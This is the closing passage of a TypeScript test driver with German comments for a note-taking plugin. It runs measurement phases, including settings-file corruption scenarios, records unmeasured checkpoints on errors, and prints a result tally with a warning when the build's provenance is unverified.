        await messeGeraete(main);
      } catch (e) {
        for (const n of GERAETE_PUNKTE) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Messung abgebrochen: ${String(e)}`);
      }
    }

    // --- 8h. Smart Apply gleich nach einem Notizwechsel (Welle 50) ----------------------------------------------------
    if (laeuft("vorlagenwahl")) {
      try {
        await messeVorlagenwahl(main);
      } catch (e) {
        for (const n of VORLAGENWAHL_PUNKTE) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Messung abgebrochen: ${String(e)}`);
      }
    }

    // --- 9. Die Einstellungsdatei: halb geschrieben, leer, fehlend und nur {} (Welle 50, Dach-README § Einstellungsdatei) --------------
    // Zuletzt, weil das Plugin dabei sechzehnmal neu startet und `data.json` zwischendurch beschädigt oder weg ist.
    if (laeuft("einstellungsdatei")) {
      try {
        await heilungZurueck();
        await messeEinstellungsdatei(main, args.klickModus());
      } catch (e) {
        for (const n of EINSTELLUNGSDATEI_PUNKTE) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Messung abgebrochen: ${String(e)}`);
      }
    }

  } finally {
    await zustand.schliesse();
    // Nach Ctrl-C druckt das Abbruch-Modul die Bilanz und beendet den Prozess selbst; hier weiterzulaufen hieße, sie zweimal zu drucken.
    if (istAbgebrochen()) return;
    settings?.close();
    main.close();
  }

  // Die Abschlusszeile trägt alle vier Zustände: ein nie erreichter Punkt gehört IN sie (CORE-TEST-19), sonst liest sich
  // „23 grün“ wie ein vollständiger Lauf. `abschluss()` setzt Exit 1 bei Rot ODER nichts gemessen.
  bilanz.abschluss();
  for (const p of bilanz.eintraege()) {
    if (p.zustand === "rot" || p.zustand === "nichts-gemessen") console.log(`  ${p.zustand === "rot" ? "✗" : "?"} ${p.name} — ${p.detail}`);
  }
  // Die Herkunfts-Warnung steht NACH der Bilanz, nicht davor: sie erscheint sonst am Anfang eines mehrminütigen Laufs
  // und ist beim Ablesen des Ergebnisses längst weggescrollt (2026-08-30: 69 Prüfpunkte auf nicht belegtem Code).
  if (herkunftsWarnung) {
    console.log(`\n⚠️  Herkunft des gemessenen Builds UNGEKLÄRT — die Bilanz oben belegt nicht,`);
    console.log(`   dass sie für den Repo-Stand gilt:\n   ${herkunftsWarnung}`);
  }
}

runDriver(main);
